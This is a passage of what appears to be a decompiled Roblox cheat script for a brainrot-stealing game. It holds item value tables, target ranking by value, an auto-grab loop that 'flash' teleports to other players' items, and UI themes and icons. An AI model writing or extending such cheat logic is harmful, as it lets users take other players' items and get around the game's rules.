		["Pizza and Ranch"] = 2,
		["Celestial Pegasus"] = 2,
		["Los Spyderinis"] = 2,
		["Los Primos"] = 1.99,
		Abyssaloco = 1.99,
		Santteo = 1.99,
		["Noo my Resume"] = 1.99,
		Cerberus = 1.98,
		["Los Jolly Combinasionas"] = 1.95,
		["Los Chillis"] = 1.95,
		["Agarrini la Palini"] = 1.95,
		["Gold Gold Gold"] = 1.89,
		["Fragola La La La"] = 1.83,
		["Festive 67"] = 1.75,
		["Trenostruzzo Turbo 4000"] = 1.74,
		["Quesadillo Vampiro"] = 1.7,
		["Conetto Morsetto"] = 1.7,
		["La Taco Combinasion"] = 1.7,
		["Lovin Rose"] = 1.59,
		["Pirulitoita Bicicleteira"] = 1.5,
		["Money Money Reindeer"] = 1.5,
		Caylusaurus = 1.5,
		["Chipso and Queso"] = 1.5,
		["W or L"] = 1.49,
		["Los Tacoritas"] = 1.49,
		["La Karkerkar Combinasion"] = 1.49,
		["Buho de Volto"] = 1.49,
		["Swaggy Bros"] = 1.49,
		["La Sahur Combinasion"] = 1.49,
		Jackorilla = 1.47,
		["La Extinct Grande"] = 1.44,
		["Los Spaghettis"] = 1.4,
		["Capitano Moby"] = 1.4,
		["La Summer Grande"] = 1.39,
		["Coco and Mango"] = 1.33,
		["Scorpino Coasterino"] = 1.32,
		["John Doe"] = 1.3,
		["Los Cupids"] = 1.29,
		["Steakini Fattini"] = 1.23,
		["Los Hotspotsitos"] = 1.19,
		["Los Jobcitos"] = 1.18,
		["Chicli Chicla"] = 1.18,
		["Los Bros"] = 1.15,
		["Rosetti Tualetti"] = 1.15,
		["La Anniversary Grande"] = 1.12,
		Orcaledon = 1.1,
		["Panda Popanda"] = 1.1,
		["Burguro And Fryuro"] = 1.09,
		["Esok Goala"] = 1,
		["List List List Sahur"] = 1,
		["Los Planitos"] = 1,
		["Swag Soda"] = 1,
		["Noo my Present"] = 1,
		["La Spooky Grande"] = 1,
		["Perrito Burrito"] = 1,
		["Los Sweethearts"] = 1,
		["Churrito Bunnito"] = 1,
		["La Ginger Sekolah"] = 1,
		["Ref Ref Ref Sahur"] = 1,
		["Cloverat Clapat"] = 1,
		GOAT = 1,
		["25"] = 1,
		["Queen Bee"] = 1,
		["Los Mariachis"] = 1,
		["Los Cornis"] = 1,
		["Rang Ring Bus"] = 1,
		["Cuadramat and Pakrahmatmamat"] = 0.99,
		["Gobblino Uniciclino"] = 0.99,
		["Los Mi Gatitos"] = 0.99,
		["La Easter Grande"] = 0.99,
		Eviledon = 0.99,
		["Los Tictacs"] = 0.99,
		["La Romantic Grande"] = 0.99,
		["Karker Sahur"] = 0.99,
		["Pelican Pachetto"] = 0.98,
		["Nacho Spyder"] = 0.97,
		["Tuff Toucan"] = 0.97,
		["Tacorita Bicicleta"] = 0.95,
		["Flipa Sandala"] = 0.95,
		["Pogo Pogo Penguin"] = 0.94,
		["La Secret Combinasion"] = 0.93,
		["La Jolly Grande"] = 0.9,
		["Var Var Var"] = 0.9,
		["Tacorillo Crocodillo"] = 0.9,
		["Chicleteira Cupideira"] = 0.9,
		["Las Sis"] = 0.89,
		["Chicleteira Champeona"] = 0.88,
		["Brunito Marsito"] = 0.88,
		["Noo my Heart"] = 0.88,
		["Mi Gatito"] = 0.87,
		["Honey Honey Bear"] = 0.86,
		["Los Sigmas"] = 0.85,
		["La Lucky Grande"] = 0.85,
		["Donkeyturbo Express"] = 0.8,
		["Cash or Card"] = 0.79,
		["Los 67"] = 0.78,
		Trickolino = 0.7,
		["Cangurato Gelato"] = 0.7,
		["Snailo Clovero"] = 0.7,
		["Garama and Madundung"] = 0.69,
		["Santa Hotspot"] = 0.69,
		["Mieteteira Bicicleteira"] = 0.69,
		["Zebrino Pianino"] = 0.68,
		["Reindeer Tralala"] = 0.65,
		["Please my Present"] = 0.65,
		["Los Puggies"] = 0.64,
		["Los Tangcitos"] = 0.62,
		["Ventoliero Pavonero"] = 0.6,
		Chimnino = 0.6,
		Nachorilla = 0.6,
		["Motorino Bumbino"] = 0.54,
		["Puffino Builderino"] = 0.53,
		["Noo my Gold"] = 0.5,
		["Horegini Boom"] = 0.5,
		["Nuclearo Dinossauro"] = 0.5,
		["Los Tralaleritos"] = 0.5,
		["Eid Eid Eid Sahur"] = 0.5,
		["Cupid Cupid Sahur"] = 0.5,
		["Los Fruits"] = 0.5,
		["Lavadorito Spinito"] = 0.5,
		["Syrup Samurai"] = 0.5,
		["Money Money Puggy"] = 0.5,
		["Torrtuginni Dragonfrutini"] = 0.5,
		["Los Burritos"] = 0.5,
		Bunnyman = 0.5,
		["Easter Easter Easter Sahur"] = 0.5,
		["Chill Puppy"] = 0.5,
		["Gelato Lumacho"] = 0.5,
		["La Vacca Lepre Lepreino"] = 0.5,
		["4th Bros"] = 0.5,
		["Pumpkini Spyderini"] = 0.5,
		["Los Chicleteiras"] = 0.5,
		["Ho Ho Ho Sahur"] = 0.5,
		["Bacuru and Egguru"] = 0.5,
		Granny = 0.5,
		["Cigno Fulgoro"] = 0.5,
		["Zombie Tralala"] = 0.5,
		Buntteo = 0.5,
		["Bombardiro Vaccariro"] = 0.5,
		["Tacoturbo Tacorito"] = 0.5,
		["Paradiso Axolottino"] = 0.5,
		["Los Quesadillas"] = 0.5,
		["Spinny Hammy"] = 0.5,
		["Los Spooky Combinasionas"] = 0.5,
		["Chicleteirina Bicicleteirina"] = 0.5,
		["La Vacca Prese Presente"] = 0.5,
		["Los Matteos"] = 0.5,
		Glaciator = 0.5,
		["Rocco Disco"] = 0.5,
		["Los 25"] = 0.5,
		["Graipuss Medussi"] = 0.5,
		["Frullato Framingo"] = 0.5,
		["Hippo Golazo"] = 0.5,
		Baskito = 0.5,
		Strawberrita = 0.5,
		["Triplito Tralaleritos"] = 0.5,
		Fishboard = 0.5,
		["Las Vaquitas Saturnitas"] = 0.5,
		["Pot Hotspot"] = 0.5,
		["Los Trios"] = 0.5,
		["Los Bunitos"] = 0.5,
		["Ketchuru and Musturu"] = 0.5,
		["Los Candies"] = 0.5,
		["Ombrello Topolino"] = 0.5,
		["Bufalino Boomberino"] = 0.5,
		["Ketupat Kepat"] = 0.5,
		["Serafinna Medusella"] = 0.5,
		["Los Combinasionas"] = 0.5,
		Arcadopus = 0.5,
		Aquarino = 0.5,
		["Los Mobilis"] = 0.5,
		["Job Job Job Sahur"] = 0.5,
		["Mariachi Corazoni"] = 0.5,
		["Gattino Hydrantino"] = 0.5,
		["Chicleteira Noelteira"] = 0.5,
		Chachechi = 0.5,
		["Burrito Bandito"] = 0.5,
		["Yess my Resume"] = 0.5,
		["Noodle Noodle Poodle"] = 0.5,
		["Chicleteira Surfeiteira"] = 0.5,
		["Los Nooo My Hotspotsitos"] = 0.5,
		["Sand Sand Sand"] = 0.5,
		["Girafini Raftini"] = 0.5,
		["Sushi Inu"] = 0.5,
		Craburger = 0.5,
		["Capitano Gullini"] = 0.5,
		["67"] = 0.5,
		["Tang Tang Keletang"] = 0.5,
		["Tictac Sahur"] = 0.5,
		["Spaghetti Tualetti"] = 0.5,
		["Rosatops Triceratino"] = 0.5,
		["La Grande Combinasion"] = 0.5,
		["Camera Ramena"] = 0.5,
		["Quesadilla Crocodila"] = 0.5,
		["1x1x1x1"] = 0.5,
		["La Cucaracha"] = 0.5,
		Bananito = 0.5,
		["Bunny Bunny Bunny Sahur"] = 0.5,
		["Luck Luck Luck Sahur"] = 0.5,
		["DJ Panda"] = 0.5,
		["Boatito Auratito"] = 0.5,
		["Los Karkeritos"] = 0.5,
		["Extinct Tralalero"] = 0.5,
		["Giftini Spyderini"] = 0.5,
		["Karkerkar Kurkur"] = 0.49,
		Gub = 0.49,
		["Burrito Bat"] = 0.49,
		["Esok Sekolah"] = 0.49,
		["Love Love Love Sahur"] = 0.45,
		["Cupid Hotspot"] = 0.45,
		["To to to Sahur"] = 0.45,
		["Los Cucarachas"] = 0.45,
		["Blackhole Goat"] = 0.45,
		["Chicleteira Bicicleteira"] = 0.44,
		Octoball = 0.4,
		["Noo my Eggs"] = 0.4,
		["Sir Mangus"] = 0.38,
		["Gelatina Volatina"] = 0.35,
		["Naughty Naughty"] = 0.3,
		["La Vacca Saturno Saturnita"] = 0.27,
		Berryno = 0.25,
		["Guerriro Digitale"] = 0.25,
		["Peschito Machito"] = 0.25,
		["Toro Españolo"] = 0.25,
		["Honey Honey Narwhal"] = 0.25,
		["Las Tralaleritas"] = 0.25,
		["Los Tortus"] = 0.25,
		["Sammyni Spyderini"] = 0.24,
		["Dul Dul Dul"] = 0.24,
		["Bisonte Giuppitere"] = 0.2,
		["Rocketini Frostini"] = 0.16,
	}, {
		bloodrot = 3.625,
		cursed = 3.258,
		crystal = 3.031,
		phantom = 3,
		candy = 3,
		galaxy = 2.978,
		radioactive = 2.907,
		yinyang = 2.821,
		lava = 2.762,
		divine = 2.62,
		rainbow = 2.513,
		cyber = 2.083,
		diamond = 1.251,
		gold = 1.042,
	}
	ui.brainrotValues = tbl5
	local v20 = function(mutation)
		return (string.gsub(string.lower(tostring(mutation)), "[^%w]", ""))
	end
	local function v21(inst2)
		local v22 = ui.brainrotValues
		local v23 = v22[inst2.Name]
		if not (v23) then
			return nil, false
		end
		v22 = (inst2.Mutation and v20(inst2.Mutation)) or "none"
		if v22 == "" then
			return v23, false
		elseif v22 == "normal" then
			return v23, false
		elseif v22 == "none" then
			return v23, false
		end
		inst2 = tbl6[v22]
		if inst2 then
			return v23 * inst2, false
		end
		return v23, true
	end
	local v24, tbl7 = function(item)
		local value = ui.brainrotValues[item.Name]
		if value and value >= (tonumber(ui.config.TrashPrice) or 0) then
			return false
		end
		return item.Income < (tonumber(ui.config.TrashIncome) or 0) * 1000000
	end, {Model = nil, Carried = {}}
	ui.carried = tbl7
	do
		local v25, tbl8, fn2 = S.GetTargets, {At = -1, Result = {}}
		ui.scanCache = tbl8
		ui.state.ResetRank = function()
			ui.scanCache.At = -1
		end
		S.GetTargets = function()
			if not (S.Boot.Booted) then
				return {}
			end
			local now2, v26 = os.clock(), ui.scanCache
			if (now2 - v26.At) >= 0.1 then
				local v27 = ui.scanCache
				v27.Result = fn2()
				v27 = ui.scanCache
				v27.At = now2
			end
			v26 = ui.scanCache
			return table.clone(v26.Result)
		end
		fn2 = function()
			local list9 = {}
			local list10 = ui.config
			local v28, list11 = list10.SkipTrash ~= false, ui.config
			local v29, list12, list13 = list11.SortByValue ~= false, {}, {}
			list9[10] = list12
			table.clear(ui.carried.Carried)
			for key5, item5 in v25() do
				if not (v28 and (v24(item5))) then
					list13[#list13 + 1] = item5
					key5 = if v29 then v21(item5) or -1 else item5.Income
					list9[10][item5] = key5
					if item5.Carried then
						if item5.Slot then
							list11 = ui.carried
							list10 = list11.Carried[item5.Model] or {}
							list10[item5.Slot] = true
							local v30 = ui.carried
							v30.Carried[item5.Model] = list10
						end
					end
				end
			end
			table.sort(list13, function(a, b)
				return list9[10][a] > list9[10][b]
			end)
			v28, v29, list10 = list13[1], ui.carried
			if v28 then
				if v28.Carried then
					list11 = ui.state
					list10 = if list11.Picked then nil else v28.Model
				else
					list10 = nil
				end
			else
				list10 = nil
			end
			v29.Model = list10
			list10, list11 = {}, ui.carried
			if not (list11.Model) then
				for key6, item6 in list13 do
					if not (item6.Carried) then
						list10[#list10 + 1] = item6
					end
				end
				if #list10 == 0 then
					if v28 then
						list10[1] = v28
					end
				end
				return list10
			end
			list11 = {}
			for key7, item7 in list13 do
				v29 = ui.carried
				if item7.Model == v29.Model then
					if not (item7.Carried) then
						list11[#list11 + 1] = item7
					end
				end
			end
			v29, list13 = v17()
			local v31 = 1
			while v31 <= #list11 do
				local list14 = {}
				local move, v32 = list9[10][list11[v31]], v31
				while true do
					local v33 = (v32 < #list11) and (list9[10][list11[v32 + 1]] >= (move - (math.abs(move) * 0.1)))
					if not v33 then
						break
					end
					v32 += 1
				end
				move = table.move(list11, v31, v32, 1, {})
				if list13 then
					local position = list13.Position
					list14[11] = position
					table.sort(move, function(a, b)
						return (a.Podium - list14[11]).Magnitude < (b.Podium - list14[11]).Magnitude
					end)
				end
				for key8, item8 in move do
					list10[#list10 + 1] = item8
				end
				v31 = v32 + 1
			end
			if #list10 == 0 then
				if v28 then
					list10[1] = v28
				end
			end
			return list10
		end
	end
	S.AutoGrab.Stop()
	S.AutoGrab.State.Enabled, S.AutoGrab.State.Active, S.AutoGrab.State.Status = false, false, "Idle"
	local function v34()
		local ok2, result2 = pcall(S.GetTargets)
		return if ok2 then result2 else {}
	end
	local v35 = function(a, b)
		return a ~= nil and b ~= nil and a.Model == b.Model and a.Slot == b.Slot and a.Name == b.Name
	end
	ui.formatIncome = v35
	local function v36()
		local v37 = ui.state
		local picked = v37.Picked
		if not (picked) then
			return nil
		end
		for key9, item9 in v34() do
			v37 = ui.formatIncome
			if v37(item9, picked) then
				return item9
			end
		end
		return nil
	end
	local v38 = function()
		local picked = ui.state.Picked
		local slots = picked and ui.carried.Carried[picked.Model]
		return slots ~= nil and slots[picked.Slot] == true
	end
	local v39 = function()
	end
	ui.refreshTargets = v39
	ui.removeESP = function(inst3)
		local v40 = ui.state
		if v40.Busy then
			return false
		elseif not S.Running then
			return false
		end
		local v41, name = inst3 == nil
		if v41 then
			v40 = ui.state
			name = v40.Picked == nil
		else
			name = v41
		end
		if inst3 then
		else
			v41 = ui.state
			if v41.Picked then
				local v42, v43 = v36(), os.clock() + 25
				while true do
					local v44, picked2 = S.Running and not v42
					if v44 then
						v40 = ui.state
						picked2 = v40.Picked
					else
						picked2 = v44
					end
					if not ((picked2 and (v38())) and (os.clock() < v43)) then
						break
					end
					picked2 = nil
					picked2, S.AutoGrab.State.Status = ui.state, "Waiting for " .. (ui.state.Picked.Name .. " to come back")
					task.wait(0.2)
					v42 = (v36())
				end
				inst3 = v42
			else
			end
		end
		inst3 = inst3 or v34()[1]
		if not (inst3) then
			ui.refreshTargets("No targets", "Bad")
			return false
		end
		v40 = ui.state
		v40.Busy = true
		S.AutoGrab.SetRun(true, ui.config.PreBlock)
		v41 = ui.state
		v41.LastResult = "Flashing to " .. inst3.Name
		S.AutoGrab.State.Enabled = true
		v41 = false
		for i3 = 1, 20, 1 do
			if not S.Running then
				break
			end
			local v45, model = xpcall(S.RunFlashTp, debug.traceback, inst3)
			S.Log("Teleport finished", "try=" .. i3, "ok=" .. tostring(v45), "result=" .. tostring(model), "last=" .. S.LastFail)
			S.CleanupRun()
			v40 = v41
			if v45 and (model == true) then
				v41 = true
				break
			end
			if not (v45) then
				v41 = v40
				break
			end
			i3 = LocalPlayer:GetAttribute("Stealing")
			if (i3 ~= nil) and (i3 ~= false) then
				v41 = true
				break
			end
			if string.find(S.LastFail, "picked brainrot is gone", 1, true) or string.find(S.LastFail, "no targets", 1, true) then
				if not (name) then
					v41 = v40
					break
				end
				inst3 = v34()[1]
				v45 = os.clock() + 25
				while true do
					i3, model = S.Running and not inst3
					if i3 then
						local v46 = ui.carried
						model = v46.Model
					else
						model = i3
					end
					if not (model and (os.clock() < v45)) then
						break
					end
					S.AutoGrab.State.Status = "Waiting for the brainrot to come back"
					task.wait(0.2)
					inst3 = v34()[1]
				end
				if not (inst3) then
					v41 = v40
					break
				end
			else
			end
			RunService.Heartbeat:Wait()
		end
		if v41 then
			v40 = ui.state
			v40.LastResult = "Landed on " .. ((inst3 and inst3.Name) or "target")
			name = if inst3 then inst3.Name else "Done"
			ui.refreshTargets(name, "Good")
		else
			S.AutoGrab.Stop()
			S.AutoGrab.State.Enabled, S.AutoGrab.State.Active = false, false
			S.AutoGrab.State.Status = "Failed"
			local v47 = ui.state
			v47.LastResult = "Failed: " .. S.LastFail
			ui.refreshTargets("Flash failed", "Bad")
		end
		S.AutoGrab.SetRun(false, v41)
		v40 = ui.state
		v40.Busy = false
		return v41
	end
	local v48 = function()
		if ui.state.Busy then
			return
		end
		local filters, target = ui.filters, nil
		if not ui.state.Picked and (filters.Search ~= "" or filters.Owner ~= "" or filters.Mutation ~= "") then
			target = ui.state.Visible[1]
			if not target then
				ui.refreshTargets("No targets", "Bad")
				return
			end
		end
		task.spawn(ui.removeESP, target)
	end
	ui.rescan = v48
	local function playerGui(arg7, arg8, arg9)
		return Color3.fromRGB(arg7, arg8, arg9)
	end
	local tbl9, list15 = function(back, panel, card, field, fieldHover, line, text, sub, faint, accent, accent2, good, bad)
		return {
			Back = back, Panel = panel, Card = card, Field = field, FieldHover = fieldHover, Line = line,
			Text = text, Sub = sub, Faint = faint, Accent = accent, Accent2 = accent2, Good = good, Bad = bad,
		}
	end, {}
	list15.Halloween = tbl9(playerGui(13, 10, 18), playerGui(18, 13, 25), playerGui(24, 18, 33), playerGui(35, 26, 48), playerGui(47, 35, 64), playerGui(58, 42, 78), playerGui(250, 240, 235), playerGui(196, 170, 200), playerGui(130, 110, 140), playerGui(255, 106, 19), playerGui(139, 92, 246), playerGui(110, 230, 150), playerGui(255, 80, 90))
	list15.Aurora = tbl9(playerGui(12, 12, 20), playerGui(16, 15, 28), playerGui(21, 20, 36), playerGui(30, 29, 50), playerGui(40, 38, 66), playerGui(48, 44, 78), playerGui(240, 238, 255), playerGui(170, 164, 205), playerGui(110, 105, 145), playerGui(150, 100, 255), playerGui(70, 200, 255), playerGui(90, 230, 160), playerGui(255, 95, 120))
	list15.Neon = tbl9(playerGui(6, 8, 14), playerGui(9, 12, 22), playerGui(12, 16, 30), playerGui(18, 24, 44), playerGui(26, 34, 60), playerGui(30, 44, 74), playerGui(225, 250, 255), playerGui(130, 190, 215), playerGui(80, 115, 140), playerGui(0, 240, 255), playerGui(255, 0, 200), playerGui(0, 255, 150), playerGui(255, 60, 100))
	list15.Galaxy = tbl9(playerGui(10, 6, 20), playerGui(15, 9, 30), playerGui(20, 12, 40), playerGui(30, 18, 58), playerGui(40, 24, 76), playerGui(52, 30, 92), playerGui(245, 235, 255), playerGui(190, 165, 230), playerGui(125, 105, 165), playerGui(190, 90, 255), playerGui(255, 90, 170), playerGui(110, 235, 190), playerGui(255, 85, 120))
	list15.Vaporwave = tbl9(playerGui(16, 10, 28), playerGui(22, 14, 38), playerGui(28, 18, 48), playerGui(40, 26, 68), playerGui(52, 34, 88), playerGui(64, 40, 104), playerGui(250, 240, 255), playerGui(200, 170, 235), playerGui(135, 115, 170), playerGui(255, 113, 206), playerGui(1, 205, 254), playerGui(5, 255, 161), playerGui(255, 90, 120))
	list15.Candy = tbl9(playerGui(20, 12, 24), playerGui(28, 16, 34), playerGui(36, 20, 44), playerGui(52, 30, 62), playerGui(66, 38, 78), playerGui(80, 46, 92), playerGui(255, 240, 252), playerGui(230, 170, 220), playerGui(160, 115, 155), playerGui(255, 110, 200), playerGui(120, 220, 255), playerGui(140, 240, 190), playerGui(255, 90, 120))
	list15.Sakura = tbl9(playerGui(18, 13, 18), playerGui(22, 15, 22), playerGui(29, 19, 28), playerGui(41, 27, 40), playerGui(53, 35, 52), playerGui(59, 38, 56), playerGui(250, 238, 246), playerGui(196, 160, 184), playerGui(138, 108, 128), playerGui(255, 105, 170), playerGui(255, 168, 120), playerGui(110, 220, 160), playerGui(255, 90, 110))
	list15.Sunset = tbl9(playerGui(16, 11, 12), playerGui(20, 13, 14), playerGui(27, 17, 18), playerGui(40, 25, 26), playerGui(53, 33, 34), playerGui(58, 36, 37), playerGui(250, 240, 236), playerGui(196, 160, 150), playerGui(136, 106, 100), playerGui(255, 122, 69), playerGui(255, 64, 129), playerGui(110, 222, 150), playerGui(255, 80, 80))
	list15.Lava = tbl9(playerGui(16, 8, 6), playerGui(24, 11, 8), playerGui(32, 14, 10), playerGui(48, 20, 14), playerGui(62, 27, 18), playerGui(74, 32, 20), playerGui(255, 240, 230), playerGui(220, 160, 130), playerGui(150, 100, 80), playerGui(255, 80, 20), playerGui(255, 200, 40), playerGui(120, 230, 120), playerGui(255, 60, 60))
	list15.Bloodrot = tbl9(playerGui(14, 5, 7), playerGui(20, 7, 10), playerGui(28, 9, 13), playerGui(42, 13, 19), playerGui(56, 17, 25), playerGui(70, 20, 30), playerGui(255, 230, 235), playerGui(215, 150, 160), playerGui(145, 95, 105), playerGui(230, 20, 60), playerGui(255, 90, 60), playerGui(110, 220, 140), playerGui(255, 70, 70))
	list15["Gold Rush"] = tbl9(playerGui(14, 12, 6), playerGui(20, 17, 8), playerGui(27, 23, 11), playerGui(40, 34, 16), playerGui(54, 45, 21), playerGui(66, 55, 24), playerGui(255, 248, 225), playerGui(220, 195, 140), playerGui(150, 130, 90), playerGui(255, 200, 40), playerGui(255, 130, 30), playerGui(140, 230, 120), playerGui(255, 90, 70))
	list15.Toxic = tbl9(playerGui(8, 12, 6), playerGui(12, 18, 9), playerGui(16, 24, 12), playerGui(24, 36, 18), playerGui(32, 48, 24), playerGui(40, 60, 28), playerGui(236, 255, 220), playerGui(170, 210, 140), playerGui(105, 140, 85), playerGui(150, 255, 40), playerGui(40, 255, 170), playerGui(150, 255, 40), playerGui(255, 80, 80))
	list15.Emerald = tbl9(playerGui(9, 15, 13), playerGui(12, 19, 17), playerGui(16, 25, 22), playerGui(24, 37, 33), playerGui(32, 49, 44), playerGui(34, 53, 46), playerGui(232, 246, 240), playerGui(150, 184, 170), playerGui(94, 124, 112), playerGui(46, 204, 138), playerGui(56, 178, 255), playerGui(132, 232, 110), playerGui(244, 98, 98))
	list15.Ocean = tbl9(playerGui(8, 12, 20), playerGui(10, 16, 26), playerGui(14, 21, 34), playerGui(22, 32, 50), playerGui(30, 43, 66), playerGui(33, 46, 70), playerGui(232, 240, 252), playerGui(146, 166, 196), playerGui(92, 110, 138), playerGui(56, 189, 248), playerGui(99, 102, 241), playerGui(74, 222, 128), playerGui(248, 113, 113))
	list15.Frostbite = tbl9(playerGui(8, 14, 20), playerGui(11, 20, 29), playerGui(14, 26, 38), playerGui(21, 38, 55), playerGui(28, 50, 72), playerGui(34, 60, 86), playerGui(235, 248, 255), playerGui(160, 200, 225), playerGui(100, 135, 160), playerGui(120, 220, 255), playerGui(200, 240, 255), playerGui(110, 240, 200), playerGui(255, 110, 130))
	list15.Midnight = tbl9(playerGui(10, 10, 10), playerGui(14, 14, 14), playerGui(19, 19, 19), playerGui(28, 28, 28), playerGui(38, 38, 38), playerGui(46, 46, 46), playerGui(245, 245, 245), playerGui(170, 170, 170), playerGui(110, 110, 110), playerGui(255, 255, 255), playerGui(150, 150, 150), playerGui(120, 230, 150), playerGui(255, 90, 90))
	list15.Rainbow = tbl9(playerGui(11, 11, 16), playerGui(15, 15, 22), playerGui(20, 20, 29), playerGui(29, 29, 42), playerGui(39, 39, 56), playerGui(46, 46, 66), playerGui(245, 245, 255), playerGui(175, 175, 200), playerGui(112, 112, 138), playerGui(255, 80, 80), playerGui(80, 160, 255), playerGui(110, 235, 160), playerGui(255, 90, 110))
	list15.Daylight = tbl9(playerGui(246, 247, 251), playerGui(238, 240, 246), playerGui(250, 251, 253), playerGui(229, 232, 240), playerGui(217, 221, 232), playerGui(212, 216, 228), playerGui(22, 24, 34), playerGui(88, 94, 114), playerGui(140, 146, 166), playerGui(124, 92, 255), playerGui(56, 148, 255), playerGui(22, 163, 94), playerGui(225, 60, 80))
	tbl9 = {
		"Halloween",
		"Aurora",
		"Neon",
		"Galaxy",
		"Vaporwave",
		"Candy",
		"Sakura",
		"Sunset",
		"Lava",
		"Bloodrot",
		"Gold Rush",
		"Toxic",
		"Emerald",
		"Ocean",
		"Frostbite",
		"Midnight",
		"Rainbow",
		"Daylight",
	}
	if not (list15[ui.config.Theme]) then
		ui.config.Theme = "Halloween"
	end
	local clone2 = table.clone(list15[ui.config.Theme])
	ui.theme = clone2
	ui.create = function(arg10, arg11, arg12)
		local inst4 = Instance.new(arg10)
		for key10, item10 in arg11 do
			inst4[key10] = item10
		end
		if arg12 then
			inst4.Parent = arg12
		end
		return inst4
	end
	ui.addCorner = function(arg13, arg14)
		local v49 = ui.create
		return v49("UICorner", {CornerRadius = UDim.new(0, arg14)}, arg13)
	end
	ui.tween = function(arg15, arg16, arg17, arg18, arg19)
		TweenService:Create(arg15, TweenInfo.new(arg17 or 0.18, arg18 or Enum.EasingStyle.Quint, arg19 or Enum.EasingDirection.Out), arg16):Play()
	end
	ui.connect = function(arg20, arg21)
		local connection = arg20:Connect(arg21)
		S.Connections[#S.Connections + 1] = connection
		return connection
	end
	local v50, tbl10 = function(input)
		return input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch
	end, {
		Binds = {},
		Grads = {},
		Icons = {},
		Hooks = {},
		Inks = {},
	}
	ui.makeDraggable = v50
	ui.themer = tbl10
	ui.themer.Ink = function()
		local a, b = ui.theme.Accent, ui.theme.Accent2
		local light = (a.R + b.R) * 0.1495 + (a.G + b.G) * 0.2935 + (a.B + b.B) * 0.057
		return if light > 0.62 then Color3.fromRGB(16, 16, 22) else Color3.new(1, 1, 1)
	end
	local v51 = function(object, property, key)
		object[property] = ui.theme[key]
		table.insert(ui.themer.Binds, {object, property, key})
		return object
	end
	ui.bindTheme = v51
	local v52 = function(object, rotation)
		local gradient = ui.create("UIGradient", {
			Color = ColorSequence.new(ui.theme.Accent, ui.theme.Accent2),
			Rotation = rotation or 0,
		}, object)
		table.insert(ui.themer.Grads, {gradient, "Accent", "Accent2"})
		return gradient
	end
	ui.addStroke = v52
	local v53 = function(object)
		local stroke = ui.create("UIStroke", {Thickness = 1, ApplyStrokeMode = Enum.ApplyStrokeMode.Border}, object)
		ui.bindTheme(stroke, "Color", "Line")
		return stroke
	end
	ui.addFieldStroke = v53
	ui.addRowLabel = function(arg22, arg23, arg24)
		local v54, tbl11, inst5 = ui.create, {BackgroundTransparency = 1}, ui.fonts
		tbl11.FontFace = inst5.Medium
		tbl11.TextSize = 13
		tbl11.TextXAlignment = Enum.TextXAlignment.Left
		tbl11.TextTruncate = Enum.TextTruncate.AtEnd
		inst5 = v54("TextLabel", tbl11, nil)
		for key11, item11 in arg23 do
			inst5[key11] = item11
		end
		arg23 = ui.bindTheme
		arg23(inst5, "TextColor3", arg24 or "Text")
		inst5.Parent = arg22
		return inst5
	end
	local tbl12 = {Shapes = {
		zap = {Lines = {{
			13,
			2,
			3,
			14,
			12,
			14,
			11,
			22,
			21,
			10,
			12,
			10,
			13,
			2,
		}}},
		crosshair = {Circles = {{12, 12, 10}}, Lines = {{22, 12, 18, 12}, {6, 12, 2, 12}, {12, 6, 12, 2}, {12, 22, 12, 18}}},
		search = {Circles = {{11, 11, 8}}, Lines = {{21, 21, 16.65, 16.65}}},
		palette = {Curves = {{
			12,
			12,
			10,
			90,
			360,
		}, {
			17,
			11,
			5,
			0,
			90,
		}}, Lines = {{22, 12, 22, 11}, {
			17,
			16,
			14.75,
			16,
			13.35,
			18.8,
			13.65,
			19.2,
			12.25,
			22,
			12,
			22,
		}}, Dots = {{13.5, 6.5, 1.3}, {17.5, 10.5, 1.3}, {8.5, 7.5, 1.3}, {6.5, 12.5, 1.3}}},
		["sliders-horizontal"] = {Lines = {
			{21, 4, 14, 4},
			{10, 4, 3, 4},
			{21, 12, 12, 12},
			{8, 12, 3, 12},
			{21, 20, 16, 20},
			{12, 20, 3, 20},
			{14, 2, 14, 6},
			{8, 10, 8, 14},
			{16, 18, 16, 22},
		}},
		star = {Lines = {{
			12,
			2,
			15.09,
			8.26,
			22,
			9.27,
			17,
			14.14,
			18.18,
			21.02,
			12,
			17.77,
			5.82,
			21.02,
			7,
			14.14,
			2,
			9.27,
			8.91,
			8.26,
			12,
			2,
		}}},
		house = {Lines = {{
			3,
			10,
			12,
			3,
			21,
			10,
			21,
			21,
			3,
			21,
			3,
			10,
		}, {
			9,
			21,
			9,
			13,
			15,
			13,
			15,
			21,
		}}},
		["user-round"] = {Circles = {{12, 8, 5}}, Curves = {{
			12,
			21,
			8,
			180,
			360,
		}}},
		x = {Lines = {{18, 6, 6, 18}, {6, 6, 18, 18}}},
		check = {Lines = {{
			20,
			6,
			9,
			17,
			4,
			12,
		}}},
		gem = {Lines = {{
			6,
			3,
			18,
			3,
			22,
			9,
			12,
			22,
			2,
			9,
			6,
			3,
		}, {
			11,
			3,
			8,
			9,
			12,
			22,
			16,
			9,
			13,
			3,
		}, {2, 9, 22, 9}}},
		funnel = {Lines = {{
			22,
			3,
			2,
			3,
			10,
			12.46,
			10,
			19,
			14,
			21,
			14,
			12.46,
			22,
			3,
		}}},
		["trash-2"] = {Lines = {
			{3, 6, 21, 6},
			{
				19,
				6,
				19,
				20,
				17,
				22,
				7,
				22,
				5,
				20,
				5,
				6,
			},
			{
				8,
				6,
				8,
				4,
				10,
				2,
				14,
				2,
				16,
				4,
				16,
				6,
			},
			{10, 11, 10, 17},
			{14, 11, 14, 17},
		}},
		timer = {Circles = {{12, 14, 8}}, Lines = {{10, 2, 14, 2}, {12, 14, 15, 11}}},
		power = {Lines = {{12, 2, 12, 12}}, Curves = {{
			12,
			12.9,
			9,
			-44.6,
			224.6,
		}}},
		keyboard = {Rects = {{
			2,
			5,
			20,
			14,
			2,
		}}, Lines = {
			{6, 9, 6.5, 9},
			{10, 9, 10.5, 9},
			{14, 9, 14.5, 9},
			{18, 9, 18.5, 9},
			{8, 14, 16, 14},
		}},
		["refresh-cw"] = {Curves = {{
			12,
			12,
			9,
			180,
			318,
		}, {
			12,
			12,
			9,
			0,
			138,
		}}, Lines = {{
			21,
			3,
			21,
			8,
			16,
			8,
		}, {
			8,
			16,
			3,
			16,
			3,
			21,
		}}},
		sparkles = {Lines = {
			{
				11,
				4,
				12.9,
				10.1,
				19,
				12,
				12.9,
				13.9,
				11,
				20,
				9.1,
				13.9,
				3,
				12,
				9.1,
				10.1,
				11,
				4,
			},
			{20, 3, 20, 7},
			{22, 5, 18, 5},
			{4, 17, 4, 21},
			{6, 19, 2, 19},
		}},
